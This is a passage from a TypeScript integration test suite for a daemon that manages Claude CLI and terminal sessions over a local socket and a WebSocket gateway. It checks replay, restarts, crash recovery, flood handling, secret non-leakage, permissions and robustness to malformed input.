  await turnDone(c, sid);
  await say(c, sid, "SCENARIO permission");
  const act = await actionOf(c, sid, "permission");
  const { c: late } = await connect(d, "late");
  const sub = await late.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  ok(sub.mode === "replay", `K14 subscribing from seq 1 replays (${short(sub)})`);
  await late.waitFor(() => late.of(sid).length >= c.of(sid).length, 5000, "replay to catch up");
  ok(same(late.of(sid).map(n => [n.seq, n.event]), c.of(sid).map(n => [n.seq, n.event])), "K14 a replay equals what a live client saw, seq for seq");
  const { c: fresh } = await connect(d, "fresh");
  const snap = await fresh.request("session.subscribe", { sessionId: sid });
  valid("SubscribeResult", snap, "snapshot subscribe");
  ok(snap.mode === "snapshot" && snap.snapshot && valid("SessionSnapshot", snap.snapshot, "snapshot"), "K14 subscribing without a seq returns a snapshot");
  ok(snap.snapshot.pendingActions?.length === 1 && snap.snapshot.pendingActions[0].actionId === act.actionId, "K14 the snapshot holds the open action");
  ok(snap.snapshot.items?.some((i: any) => i.kind === "assistant" && i.text?.startsWith("Hello from the fake")), "K14 the snapshot holds the conversation so far");
  ok(snap.nextSeq === lastSeq(c, sid) + 1, `K14 the snapshot says which seq comes next (${snap.nextSeq} vs ${lastSeq(c, sid) + 1})`);
  await fresh.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "allow" } });
  await turnDone(fresh, sid);
  ok(fresh.of(sid)[0]?.seq === snap.nextSeq, "K14 events after a snapshot start at its nextSeq");
  const far = await fresh.request("session.subscribe", { sessionId: sid, fromSeq: 999999 });
  ok(far.mode === "snapshot", "K14 a seq from the future gets a snapshot");
  c.close(); late.close(); fresh.close(); await d.teardown();
});

// ---- K15: the daemon dies while a question is open; the session lives on
scenario(["K15"], "daemon restart", async () => {
  const r = root();
  const d1 = new Daemon(r); await d1.start();
  let { c } = await connect(d1);
  const { sid } = await claudeSession(c, d1);
  await say(c, sid, "SCENARIO question");
  const act = await actionOf(c, sid, "question");
  const before = lastSeq(c, sid);
  const pidBefore = Number(readFileSync(join(d1.fakeLog, `${sid}.pid`), "utf8"));
  c.close(); await d1.kill("SIGKILL");
  await sleep(300);
  let alive = true; try { process.kill(pidBefore, 0); } catch { alive = false; }
  ok(alive, "K15 claude keeps running while the daemon is down");
  const d2 = new Daemon(r); await d2.start();
  ({ c } = await connect(d2));
  const list = (await c.request("session.list")).sessions;
  const s = list.find((x: any) => x.sessionId === sid);
  ok(s && s.state === "waiting" && s.pendingActions === 1, `K15 after a restart the session is still listed, waiting (${short(s)})`);
  const sub = await c.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  await c.waitFor(() => lastSeq(c, sid) >= before, 5000, "replay after restart");
  const reAct = c.of(sid).filter(n => n.event.type === "action.requested").map(n => n.event.action);
  ok(reAct.length === 1 && reAct[0].actionId === act.actionId, `K15 the open question is the same action, asked once (${reAct.length})`);
  ok(seqsMonotonic(c, sid), "K15 seqs continue without gaps or reuse across the restart");
  await c.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers: { "Which file name should I use?": "alpha.txt", "Which sections should the file have?": ["Summary"] } } });
  await turnDone(c, sid, before);
  ok(Number(readFileSync(join(d2.fakeLog, `${sid}.pid`), "utf8")) === pidBefore && runsOf(d2, sid).length === 1, "K15 the same claude process got the answer (no restart of claude)");
  ok(responsesTo(d2, sid).length === 1, "K15 claude received exactly one answer");
  void sub;
  // a turn that streams while the daemon is down loses nothing
  const from = lastSeq(c, sid);
  await say(c, sid, "SCENARIO ticks 30");
  await c.waitFor(() => textOf(c, sid, from).includes("tick 2;"), 6000, "ticks start");
  c.close(); await d2.kill("SIGKILL");
  await sleep(1500);
  const d3 = new Daemon(r); await d3.start();
  ({ c } = await connect(d3));
  await c.request("session.subscribe", { sessionId: sid, fromSeq: from + 1 });
  await turnDone(c, sid, from);
  const ticks = [...textOf(c, sid, from).matchAll(/tick (\d+);/g)].map(m => Number(m[1]));
  ok(same(ticks, Array.from({ length: 30 }, (_, i) => i + 1)), `K15 a turn that streamed while the daemon was down arrives whole and in order (${ticks.length} ticks)`);
  ok(seqsMonotonic(c, sid), "K15 seqs stay continuous through a second restart");
  c.close(); await d3.teardown();
});

// ---- K16 K17: claude crashes, is restarted with --resume; stopping
scenario(["K16", "K17", "K26"], "crash, restart, stop", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO crash 3");
  const ex = await c.waitEvent(sid, e => e.type === "exited", 8000, "exited");
  ok(ex.event.code === 3, `K16 a crash ends the session with its exit code (${short(ex.event)})`);
  ok((await c.request("session.get", { sessionId: sid })).session.state === "exited", "K16 the session reads exited");
  const sendDead = await c.try("session.send", { sessionId: sid, text: "hello?" });
  ok(sendDead.error?.code === -32003, "K16 sending to an exited session is refused");
  await c.request("session.restart", { sessionId: sid });
  await c.waitEvent(sid, e => e.type === "state" && e.state === "idle" && true, 8000, "restarted idle").catch(() => undefined);
  const runs = runsOf(d, sid);
  const a: string[] = runs[1]?.argv ?? [];
  ok(runs.length === 2 && (a.includes("--resume") && a[a.indexOf("--resume") + 1] === sid || a.includes(`--resume=${sid}`)) && !a.includes("--session-id"), `K16 a restart resumes the same conversation (${short(a)})`);
  ok(runs[1]?.resumeInterruptedTurn === "1", "K16 a turn cut short is resumed (CLAUDE_CODE_RESUME_INTERRUPTED_TURN=1)");
  const from = lastSeq(c, sid);
  await say(c, sid, "SCENARIO hello");
  await turnDone(c, sid, from);
  ok(seqsMonotonic(c, sid), "K16 the seqs continue after a restart");
  // stop while a question is open: claude cancels it, the action is cancelled
  const s2 = await claudeSession(c, d);
  await say(c, s2.sid, "SCENARIO question");
  const q = await actionOf(c, s2.sid, "question");
  await c.request("session.stop", { sessionId: s2.sid });
  const ex2 = await c.waitEvent(s2.sid, e => e.type === "exited", 8000, "stopped");
  ok(c.of(s2.sid).some(n => n.event.type === "action.resolved" && n.event.actionId === q.actionId && n.event.resolution === "cancelled"), "K17 stopping cancels an open action and says so");
  ok(ex2.event.code === 1 || ex2.event.code === 0, "K17 a graceful stop closes claude's input and lets it exit");
  const s3 = await claudeSession(c, d);
  await say(c, s3.sid, "SCENARIO slow");
  await c.waitFor(() => textOf(c, s3.sid).length >= 2, 6000, "slow");
  await c.request("session.stop", { sessionId: s3.sid, force: true });
  const ex3 = await c.waitEvent(s3.sid, e => e.type === "exited", 8000, "killed");
  ok(ex3.event.signal === "SIGKILL" || ex3.event.signal === 9 || ex3.event.code === null, `K17 a forced stop kills (${short(ex3.event)})`);
  const rm = await c.try("session.remove", { sessionId: s2.sid });
  ok(rm.result !== undefined && !(await c.request("session.list")).sessions.some((x: any) => x.sessionId === s2.sid), "K26 an exited session can be removed");
  ok(!existsSync(join(d.dataDir, "sessions", s2.sid)), "K26 removing deletes its files");
  const s4 = await claudeSession(c, d);
  const rm2 = await c.try("session.remove", { sessionId: s4.sid });
  ok(rm2.error?.code === -32003 || rm2.error?.code === -32004, `K26 a running session cannot be removed (${short(rm2)})`);
  c.close(); await d.teardown();
});

// ---- K18: a flood, a fast client and one that does not read
scenario(["K18"], "flood", async () => {
  const d = await daemon();
  const { c } = await connect(d, "fast");
  const { sid } = await claudeSession(c, d);
  const stalled = net.createConnection(d.ready.socket);
  await new Promise(r => stalled.on("connect", r));
  stalled.pause();
  stalled.write(JSON.stringify({ jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "1.0", client: { name: "stalled", version: "x" } } }) + "\n");
  stalled.write(JSON.stringify({ jsonrpc: "2.0", id: 2, method: "session.subscribe", params: { sessionId: sid } }) + "\n");
  await sleep(200);
  const t0 = Date.now();
  await say(c, sid, "SCENARIO flood 20000");
  const done = await c.waitFor(() => c.of(sid).find(n => n.event.type === "turn.completed"), 30000, "flood done");
  const secs = (Date.now() - t0) / 1000;
  const text = textOf(c, sid);
  let expect = ""; for (let i = 0; i < 20000; i++) expect += `${i % 10}`;
  ok(text === expect, `K18 a fast client gets all 20,000 deltas in order (${text.length} chars)`);
  ok(secs < 25, `K18 the flood is through in under 25 s (${secs.toFixed(1)} s)`);
  ok(done && seqsMonotonic(c, sid), "K18 no seq is skipped for a client that keeps up");
  const { c: other } = await connect(d, "other");
  const t1 = Date.now();
  const listed = await other.request("session.list");
  ok(Date.now() - t1 < 2000 && listed.sessions.length === 1, "K18 a client that stops reading does not stall the daemon");
  stalled.destroy();
  c.close(); other.close(); await d.teardown();
});

// ---- K19 K20 K21: text integrity, rate limits, privacy
scenario(["K19", "K20", "K21"], "integrity and privacy", async () => {
  const secret = `s3cr3t-${randomBytes(8).toString("hex")}`;
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d, { env: { MORNDO_TEST_SECRET: secret } });
  await say(c, sid, "SCENARIO unicode");
  await turnDone(c, sid);
  const want = "RTL שלום · CJK 漢字かな · emoji 👩\u200D💻🧪 · combining é · ANSI \u001b[31mred\u001b[0m · tab\tend";
  ok(textOf(c, sid) === want, `K19 text arrives byte for byte, escape codes included (${short(textOf(c, sid))})`);
  const from = lastSeq(c, sid);
  await say(c, sid, "SCENARIO ratelimit");
  await turnDone(c, sid, from);
  const rl = c.of(sid).find(n => n.event.type === "claude.rateLimit")?.event;
  ok(rl?.status === "allowed_warning" && rl?.rateLimitType === "seven_day" && Math.abs((rl?.utilization ?? 0) - 0.81) < 1e-9 && typeof rl?.resetsAt === "string", `K20 a rate-limit event carries status, window, utilization and reset time (${short(rl)})`);
  const rt = c.of(sid).find(n => n.event.type === "claude.retry")?.event;
  ok(rt?.attempt === 1 && rt?.maxRetries === 10 && rt?.delayMs === 500 && rt?.errorStatus === 529 && rt?.error === "overloaded", `K20 an API retry is an event (${short(rt)})`);
  const run = runsOf(d, sid)[0];
  ok(run?.secretSet === true && run?.secretSha256 === createHash("sha256").update(secret).digest("hex"), "K21 a secret env value reaches the process unchanged");
  const files: string[] = [];
  const walk = (dir: string) => { for (const f of readdirSync(dir)) { const p = join(dir, f); const st = statSync(p); if (st.isDirectory()) walk(p); else if (st.isFile()) files.push(p); } };
  walk(d.dataDir);
  if (existsSync(d.runDir)) walk(d.runDir);
  const leaks = files.filter(f => { try { const s = readFileSync(f, "latin1"); return s.includes(secret) || s.includes("owner@example.test") || s.includes("Example Org"); } catch { return false; } });
  ok(files.length > 0 && leaks.length === 0, `K21 no env value, account email or organisation is written to disk (${leaks.slice(0, 3).join(", ")})`);
  const wire = JSON.stringify(c.raw);
  ok(!wire.includes(secret) && !wire.includes("owner@example.test") && !wire.includes("Example Org"), "K21 none of them reaches a client");
  const info = (await c.request("session.get", { sessionId: sid })).session;
  ok(!JSON.stringify(info).includes(secret), "K21 session.get names no env value");
  c.close(); await d.teardown();
});

// ---- K22 K23: terminal sessions
scenario(["K22", "K23"], "terminal", async () => {
  const r = root();
  const d1 = new Daemon(r); await d1.start();
  let { c } = await connect(d1);
  const cwd = join(r, "pty"); mkdirSync(cwd);
  const script = 'printf "\\033[31mred\\033[0m wide:漢字\\n"; stty size; read x; echo "got $x"; while read y; do if [ "$y" = size ]; then stty size; else echo "line $y"; fi; [ "$y" = quit ] && exit 7; done';
  const created = await c.request("session.create", { engine: "pty", cwd, title: "shell", pty: { command: ["/bin/sh", "-c", script], cols: 100, rows: 30 } });
  valid("SessionInfo", created.session, "pty create");
  const sid = created.session.sessionId;
  await c.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
  const out = () => Buffer.concat(c.of(sid).filter(n => n.event.type === "output").map(n => Buffer.from(n.event.data, "base64"))).toString("utf8");
  await c.waitFor(() => out().includes("30 100"), 8000, "stty size");
  ok(out().includes("\u001b[31mred\u001b[0m") && out().includes("漢字"), "K22 output arrives as the program wrote it, colours and wide characters included");
  await c.request("session.input", { sessionId: sid, data: Buffer.from("abc\r").toString("base64") });
  await c.waitFor(() => out().includes("got abc"), 5000, "input echo");
  ok(out().includes("got abc"), "K22 input reaches the program");
  await c.request("session.resize", { sessionId: sid, cols: 120, rows: 40 });
  await c.request("session.input", { sessionId: sid, data: Buffer.from("size\r").toString("base64") });
  await c.waitFor(() => out().includes("40 120"), 5000, "resize");
  ok(c.of(sid).some(n => n.event.type === "resized" && n.event.cols === 120 && n.event.rows === 40), "K22 a resize reaches the program and is an event");
  const snap = await (await connect(d1, "snap")).c.request("session.subscribe", { sessionId: sid });
  ok(snap.mode === "snapshot" && snap.snapshot.screen && snap.snapshot.screen.cols === 120 && snap.snapshot.screen.rows === 40, `K22 a terminal snapshot has the screen size (${short(snap.snapshot?.screen && { ...snap.snapshot.screen, vt: undefined })})`);
  const vt = Buffer.from(snap.snapshot.screen.vt, "base64").toString("utf8");
  ok(vt.includes("red") && vt.includes("\u001b[") && snap.snapshot.screen.text.includes("got abc") && snap.snapshot.screen.text.includes("漢字"), "K22 the snapshot redraws the screen with its colours (vt) and as text");
  ok(typeof snap.snapshot.screen.cursor?.row === "number" && typeof snap.snapshot.screen.alternate === "boolean", "K22 the snapshot has the cursor and the alternate-screen flag");
  const wrong = await c.try("session.send", { sessionId: sid, text: "x" });
  ok(wrong.error?.code === -32002, "K22 a claude-only method on a terminal session is refused with -32002");
  // the daemon dies; the program keeps running and its output is kept
  const before = lastSeq(c, sid);
  c.close(); await d1.kill("SIGKILL");
  const d2 = new Daemon(r); await d2.start();
  ({ c } = await connect(d2));
  await c.request("session.subscribe", { sessionId: sid, fromSeq: before + 1 });
  await c.request("session.input", { sessionId: sid, data: Buffer.from("after\r").toString("base64") });
  const out2 = () => Buffer.concat(c.of(sid).filter(n => n.event.type === "output").map(n => Buffer.from(n.event.data, "base64"))).toString("utf8");
  await c.waitFor(() => out2().includes("line after"), 6000, "input after restart");
  ok(out2().includes("line after"), "K23 after a daemon restart input still reaches the same program");
  await c.request("session.input", { sessionId: sid, data: Buffer.from("quit\r").toString("base64") });
  const ex = await c.waitEvent(sid, e => e.type === "exited", 6000, "pty exit");
  ok(ex.event.code === 7, `K23 the program's exit code is reported (${short(ex.event)})`);
  // output written while the daemon is down is kept, in order
  const ticker = await c.request("session.create", { engine: "pty", cwd, title: "ticks", pty: { command: ["/bin/sh", "-c", 'i=1; while [ $i -le 30 ]; do echo "tick $i"; i=$((i+1)); sleep 0.1; done; sleep 30'], cols: 80, rows: 24 } });
  const tk = ticker.session.sessionId;
  await sleep(500);
  c.close(); await d2.kill("SIGKILL");
  await sleep(1500);
  const d3 = new Daemon(r); await d3.start();
  ({ c } = await connect(d3));
  await sleep(2000);
  await c.request("session.subscribe", { sessionId: tk, fromSeq: 1 });
  const ticks = () => Buffer.concat(c.of(tk).filter(n => n.event.type === "output").map(n => Buffer.from(n.event.data, "base64"))).toString("utf8");
  // A slow runner takes a while to bring the session back after the restart: wait long, and let the count below say
  // what arrived.
  await c.waitFor(() => ticks().includes("tick 30"), 20000, "all ticks").catch(() => undefined);
  const nums = [...ticks().matchAll(/tick (\d+)/g)].map(m => Number(m[1]));
  ok(same(nums, Array.from({ length: 30 }, (_, i) => i + 1)), `K23 output written while the daemon was down is kept, in order (${nums.length} ticks)`);
  await c.request("session.stop", { sessionId: tk, force: true });
  // a full-screen program: the snapshot says alternate screen
  const tui = await c.request("session.create", { engine: "pty", cwd, title: "tui", pty: { command: ["/bin/sh", "-c", 'printf "\\033[?1049h\\033[2J\\033[HFULLSCREEN"; sleep 30'], cols: 80, rows: 24 } });
  const tsid = tui.session.sessionId;
  await sleep(700);
  const ts = await c.request("session.subscribe", { sessionId: tsid });
  ok(ts.snapshot?.screen?.alternate === true && ts.snapshot.screen.text.includes("FULLSCREEN"), "K22 a snapshot of a full-screen program is on the alternate screen");
  await c.request("session.stop", { sessionId: tsid, force: true });
  c.close(); await d3.teardown();
});

// ---- K24 K25: the gateway and permissions
scenario(["K24", "K25"], "gateway and permissions", async () => {
  const token = randomBytes(24).toString("hex");
  const d = await daemon({ ws: true, token });
  ok(typeof d.ready.ws === "string" && /^127\.0\.0\.1:\d+$/.test(d.ready.ws), `K24 the ready line names the gateway address (${d.ready.ws})`);
  const url = `ws://${d.ready.ws}/v1`;
  const noAuth = await Client.ws(url, {}).then(() => "open", (e: any) => e.status ?? "error");
  ok(noAuth === 401, `K24 the gateway refuses a client without a token (${noAuth})`);
  const badAuth = await Client.ws(url, { Authorization: "Bearer nope" }).then(() => "open", (e: any) => e.status ?? "error");
  ok(badAuth === 401, `K24 the gateway refuses a wrong token (${badAuth})`);
  const w = await Client.ws(url, { Authorization: `Bearer ${token}` });
  const init = await w.request("initialize", { protocolVersion: "1.0", client: { name: "gateway", version: "check" } });
  ok(init?.protocolVersion?.startsWith("1."), "K24 with the token the gateway speaks the same protocol");
  const cwd = join(d.root, "gw"); mkdirSync(cwd);
  const created = await w.request("session.create", { engine: "claude", cwd });
  const sid = created.session.sessionId;
  await w.request("session.subscribe", { sessionId: sid });
  await w.request("session.send", { sessionId: sid, text: "SCENARIO question" });
  const act = await actionOf(w, sid, "question");
  const { c } = await connect(d, "socket");
  await c.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "answers", answers: { "Which file name should I use?": "beta.txt", "Which sections should the file have?": ["Intro"] } } });
  await turnDone(w, sid);
  ok(w.of(sid).some(n => n.event.type === "action.resolved" && n.event.by === "socket"), "K24 a question asked over the gateway can be answered over the socket");
  const runMode = statSync(d.runDir).mode & 0o777;
  const sockMode = statSync(d.ready.socket).mode & 0o777;
  ok(runMode === 0o700, `K25 the run directory is 0700 (${runMode.toString(8)})`);
  ok((sockMode & 0o077) === 0, `K25 the socket is not open to group or others (${sockMode.toString(8)})`);
  ok((statSync(d.dataDir).mode & 0o077) === 0, "K25 the data directory is private");
  w.close(); c.close(); await d.teardown();
});

// ---- K28: bad input never kills a connection or a session
scenario(["K28"], "robustness", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const errs: any[] = [];
  const marker = c.raw.length;
  c.send("this is not json");
  await c.waitFor(() => c.raw.slice(marker).find(m => m.error?.code === -32700), 3000, "parse error").catch(() => undefined);
  errs.push(c.raw.slice(marker).find(m => m.error?.code === -32700));
  ok(errs[0], "K28 a line that is not JSON gets -32700 and the connection stays");
  const unknown = await c.try("session.fly", {});
  ok(unknown.error?.code === -32601, "K28 an unknown method gets -32601");
  const badParams = await c.try("session.create", { engine: "teleporter", cwd: "/" });
  ok(badParams.error?.code === -32602, "K28 invalid params get -32602");
  const noSession = await c.try("session.get", { sessionId: "00000000-0000-4000-8000-000000000000" });
  ok(noSession.error?.code === -32001, "K28 an unknown session gets -32001");
  const nocwd = await c.try("session.create", { engine: "claude", cwd: join(d.root, "does-not-exist") });
  ok(nocwd.error?.code === -32602, "K28 a missing working directory is refused before anything starts");
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO garbage");
  await turnDone(c, sid);
  ok(textOf(c, sid).startsWith("Hello from the fake"), "K28 a session survives a line from claude that is not JSON and a frame of an unknown type");
  ok(c.of(sid).some(n => n.event.type === "notice"), "K28 the unknown frame is kept as a notice, not dropped silently");
  const still = await c.request("session.list");
  ok(still.sessions.length === 1, "K28 the connection still works after all of it");
  c.close(); await d.teardown();
});

// ---- K29: many sessions at once
scenario(["K29"], "many sessions", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const sids: string[] = [];
  for (let i = 0; i < 20; i++) sids.push((await claudeSession(c, d)).sid);
  await Promise.all(sids.map(s => say(c, s, "SCENARIO hello")));
  await Promise.all(sids.map(s => turnDone(c, s)));
  ok(sids.every(s => textOf(c, s) === "Hello from the fake. Ünïcödé ✓ 日本語 🙂"), "K29 twenty sessions run side by side and each gets its own text");
  ok(sids.every(s => seqsMonotonic(c, s)), "K29 each session has its own seq");
  c.close(); await d.teardown();
});

// ---- K30: drawn sequences of operations, with invariants
scenario(["K30"], "drawn", async () => {
  const r = root();
  let d = new Daemon(r); await d.start();
  let { c } = await connect(d);
  const sids: string[] = [];
  for (let i = 0; i < 4; i++) sids.push((await claudeSession(c, d)).sid);
  const answered = new Map<string, number>();
  const steps: string[] = [];
  for (let step = 0; step < 24; step++) {
    const sid = pick(sids);
    const info = (await c.request("session.get", { sessionId: sid })).session;
    const open = (await c.request("session.subscribe", { sessionId: sid })).snapshot?.pendingActions ?? [];
    const move = open.length ? pick(["answer", "answer", "restart-daemon", "interrupt"]) : info.state === "idle" ? pick(["ask", "ask", "hello", "restart-daemon"]) : "wait";
    steps.push(`${sid.slice(0, 4)}:${move}`);
    if (move === "ask") await say(c, sid, pick(["SCENARIO permission", "SCENARIO question", "SCENARIO plan"]));
    if (move === "hello") await say(c, sid, "SCENARIO hello");
    if (move === "answer") {
      const a = open[0];
      const answer = a.kind === "question" ? { kind: "answers", answers: Object.fromEntries(a.questions.map((q: any) => [q.question, q.multiSelect ? [q.options[0].label] : q.options[1].label])) }
        : a.kind === "plan" ? pick([{ kind: "approvePlan" }, { kind: "rejectPlan", feedback: "smaller" }]) : pick([{ kind: "allow" }, { kind: "deny", message: "no" }]);
      const res = await c.try("session.answer", { sessionId: sid, actionId: a.actionId, answer });
      if (res.result !== undefined) answered.set(a.actionId, (answered.get(a.actionId) ?? 0) + 1);
    }
    if (move === "interrupt") await c.request("session.interrupt", { sessionId: sid });
    if (move === "restart-daemon") { c.close(); await d.kill("SIGKILL"); d = new Daemon(r); await d.start(); ({ c } = await connect(d)); }
    await sleep(rand(100, 400));
  }
  for (const sid of sids) {
    const responses = responsesTo(d, sid).map(m => m.response.request_id);
    const dup = responses.filter((x, i) => responses.indexOf(x) !== i);
    ok(dup.length === 0, `K30 no action reaches claude twice (${sid.slice(0, 8)}; steps ${steps.join(" ")}; seed ${SEED})`);
    const { c: v } = await connect(d, "verify");
    const last = (await v.request("session.get", { sessionId: sid })).session.lastSeq;
    await v.request("session.subscribe", { sessionId: sid, fromSeq: 1 });
    await v.waitFor(() => (v.of(sid).at(-1)?.seq ?? 0) >= last, 8000, "full replay");
    ok(seqsMonotonic(v, sid), `K30 the full replay has no gap or duplicate (${sid.slice(0, 8)})`);
    const requested = new Set(v.of(sid).filter(n => n.event.type === "action.requested").map(n => n.event.action.actionId));
    const resolved = new Set(v.of(sid).filter(n => n.event.type === "action.resolved").map(n => n.event.actionId));
    const openNow = ((await v.request("session.subscribe", { sessionId: sid })).snapshot?.pendingActions ?? []).map((a: any) => a.actionId);
    ok([...requested].every(id => resolved.has(id) || openNow.includes(id)), `K30 every action asked is either resolved or still open (${sid.slice(0, 8)})`);
    ok([...answered.keys()].every(id => !requested.has(id) || resolved.has(id)), `K30 every accepted answer is resolved in the record (${sid.slice(0, 8)})`);
    v.close();
  }
  c.close(); await d.teardown();
});

// ---- K31: turns are the CLI's to count — merged and folded sends never leave a session reading "running"
scenario(["K31"], "merged turns", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const settled = async (sid: string, what: string) => {
    const end = Date.now() + 4000;
    let st = "";
    while (Date.now() < end) { st = (await c.request("session.get", { sessionId: sid })).session.state; if (st === "idle") break; await sleep(100); }
    await sleep(800);
    const later = (await c.request("session.get", { sessionId: sid })).session.state;
    ok(st === "idle" && later === "idle", `K31 ${what}: the session reads idle once the CLI is done (${st}, then ${later})`);
  };
  // folded: two messages sent while a permission waits become part of the running turn
  const a = await claudeSession(c, d);
  await say(c, a.sid, "SCENARIO permissionfold");
  const act = await actionOf(c, a.sid, "permission");
  await say(c, a.sid, "also check A");
  await say(c, a.sid, "also check B");
  await c.request("session.answer", { sessionId: a.sid, actionId: act.actionId, answer: { kind: "allow" } });
  const done = await turnDone(c, a.sid);
  ok(/folded: also check A \| also check B/.test(done.event.result ?? textOf(c, a.sid)), `K31 messages sent during a tool round reach the CLI (${short(done.event.result)})`);
  await settled(a.sid, "after a turn that folded two sends");
  // merged: two messages queued while a turn runs are run by the CLI as one turn
  const b = await claudeSession(c, d);
  await say(c, b.sid, "SCENARIO ticks 6");
  await sleep(150);
  await say(c, b.sid, "SCENARIO echo first");
  await say(c, b.sid, "second");
  await c.waitFor(() => c.of(b.sid).filter(n => n.event.type === "turn.completed").length >= 2, 15000, "two turns");
  ok(textOf(c, b.sid).includes("echo: SCENARIO echo first\nsecond"), "K31 the queued sends ran as one turn");
  await settled(b.sid, "after queued sends merged into one turn");
  // a session whose last turn completed is not resumed as an interrupted turn
  await c.request("session.stop", { sessionId: b.sid });
  await c.waitEvent(b.sid, e => e.type === "exited", 8000, "exited");
  await c.request("session.restart", { sessionId: b.sid });
  await c.waitFor(() => runsOf(d, b.sid).length >= 2, 8000, "second run");
  ok(runsOf(d, b.sid)[1]?.resumeInterruptedTurn !== "1", "K31 a session whose turns all completed restarts without the interrupted-turn flag");
  c.close(); await d.teardown();
});

// ---- K32: subagents — their items carry the parent tool call, interleaved frames never collide
scenario(["K32"], "subagents", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO subagents");
  const act = await actionOf(c, sid, "permission");
  ok(act.agentId === "agent-price" && act.toolName === "Read", `K32 a subagent's permission names its agent (${short([act.agentId, act.toolName])})`);
  await c.request("session.answer", { sessionId: sid, actionId: act.actionId, answer: { kind: "allow" } });
  await turnDone(c, sid);
  const items = c.of(sid).filter(n => n.event.type === "item.completed").map(n => n.event.item);
  const agents = items.filter(i => i.kind === "toolUse" && i.toolName === "Agent").map(i => i.toolUseId);
  ok(agents.length === 2, `K32 both Agent calls are items (${agents.length})`);
  const nested = items.filter(i => i.parentToolUseId);
  ok(nested.length >= 6 && nested.every(i => agents.includes(i.parentToolUseId)), `K32 the subagents' items carry their Agent call's id (${nested.length} nested)`);
  const prompts = items.filter(i => i.kind === "user" && i.parentToolUseId);
  ok(prompts.length === 2 && prompts.some(i => i.text === "Look up the price.") && !items.some(i => i.kind === "notice" && /Look up the (price|date)/.test(i.text ?? "")), "K32 a subagent's prompt is a user item under its Agent call, not a notice");
  const ids = items.map(i => i.itemId);
  ok(new Set(ids).size === ids.length, `K32 interleaved messages give distinct item ids (${ids.length} items, ${new Set(ids).size} ids)`);
  const snap = await (await connect(d, "snap")).c.request("session.subscribe", { sessionId: sid });
  const snapIds = new Set((snap.snapshot?.items ?? []).map((i: any) => i.itemId));
  ok(ids.every(id => snapIds.has(id)), "K32 the snapshot keeps every item, none overwritten");
  c.close(); await d.teardown();
});

// ---- K33: compaction is an item of its own, and the CLI's command tags are not shown raw
scenario(["K33"], "compaction", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid } = await claudeSession(c, d);
  await say(c, sid, "SCENARIO compact");
  await turnDone(c, sid);
  const items = c.of(sid).filter(n => n.event.type === "item.completed").map(n => n.event.item);
  const comp = items.find(i => i.kind === "compaction");
  ok(comp && comp.trigger === "manual" && /price list/.test(comp.text ?? ""), `K33 a compaction is one item with its trigger and summary (${short(comp)})`);
  const all = JSON.stringify(c.of(sid).map(n => n.event));
  ok(!all.includes("<local-command-stdout>") && items.some(i => /Compacted/.test(i.text ?? "")), "K33 the CLI's command output shows without its tags");
  c.close(); await d.teardown();
});

// ---- K34: a long lane can always be opened: bounded snapshots, history in pages, a big item on demand
scenario(["K34"], "long lanes", async () => {
  const d = await daemon();
  const { c } = await connect(d);
  const { sid, seq } = await unwatchedSession(c, d, "long lane");
  await say(c, sid, "SCENARIO bigresults 45");
  await unwatchedTurn(c, sid, seq, 45, 60000);
  const { c: late } = await connect(d, "late");
  const t0 = Date.now();
  const snap = await late.request("session.subscribe", { sessionId: sid }, 20000).catch((e: any) => ({ error: e }));
  ok(snap.mode === "snapshot" && !late.closed, `K34 a 45 MB conversation can still be opened (${short(snap.error ?? snap.mode)})`);
  const size = JSON.stringify(snap).length;
  ok(size < 8 * 1024 * 1024 && Date.now() - t0 < 10000, `K34 its snapshot is bounded (${(size / 1048576).toFixed(1)} MB in ${Date.now() - t0} ms)`);
  const items: any[] = snap.snapshot?.items ?? [];
  ok(snap.snapshot?.olderItems === true, "K34 the snapshot says older items exist");
  ok(items.every(i => (i.text ?? "").length <= 70000) && items.some(i => i.truncated === true), "K34 big items in a snapshot are cut, and say so");
  const big = items.find(i => i.truncated === true);
  const full = await late.request("session.item", { sessionId: sid, itemId: big?.itemId });
  ok((full.item?.text ?? "").length > 1000000 && !full.item?.truncated, "K34 session.item returns a cut item whole");
  let before = items[0]?.itemId, pages = 0, seen = 0, more = true, first: any;
  while (more && pages < 200) {
    const h = await late.request("session.history", { sessionId: sid, before, limit: 20 });
    pages++; seen += h.items.length; more = h.more; if (h.items.length) { before = h.items[0].itemId; first = h.items[0]; }
    if (!h.items.length) break;
  }
  ok(!more && first && (first.kind === "user" && /bigresults/.test(first.text ?? "")), `K34 session.history pages back to the first item (${pages} pages, ${seen} items, first ${short(first?.kind)})`);
  late.close(); c.close(); await d.teardown();
});

// ---- K35: hardening found by the security review
scenario(["K35", "K37"], "hardening", async () => {
  // a token file others may read is refused
  const r = root();
  const loose = join(r, "token"); writeFileSync(loose, randomBytes(24).toString("hex")); chmodSync(loose, 0o644);
  const res = spawnSync(SESSIOND, ["--data-dir", join(r, "data"), "--run-dir", join(r, "run"), "--claude-bin", FAKE, "--keeper-bin", KEEPER, "--ws", "127.0.0.1:0", "--token-file", loose], { encoding: "utf8", timeout: 10000 });
  ok(res.status !== 0 && /permission|mode|readable/i.test(res.stderr ?? ""), `K35 a token file readable by others is refused (exit ${res.status}: ${short((res.stderr ?? "").slice(-160))})`);
  // the gateway closes silent connections and is not starved by many of them
  const token = randomBytes(24).toString("hex");
  const d = await daemon({ ws: true, token });
  const [host, port] = d.ready.ws!.split(":");
  const silent = net.createConnection(Number(port), host);
  const closedAt = await new Promise<number>(res2 => { const t0 = Date.now(); silent.on("close", () => res2(Date.now() - t0)); setTimeout(() => res2(-1), 15000); });
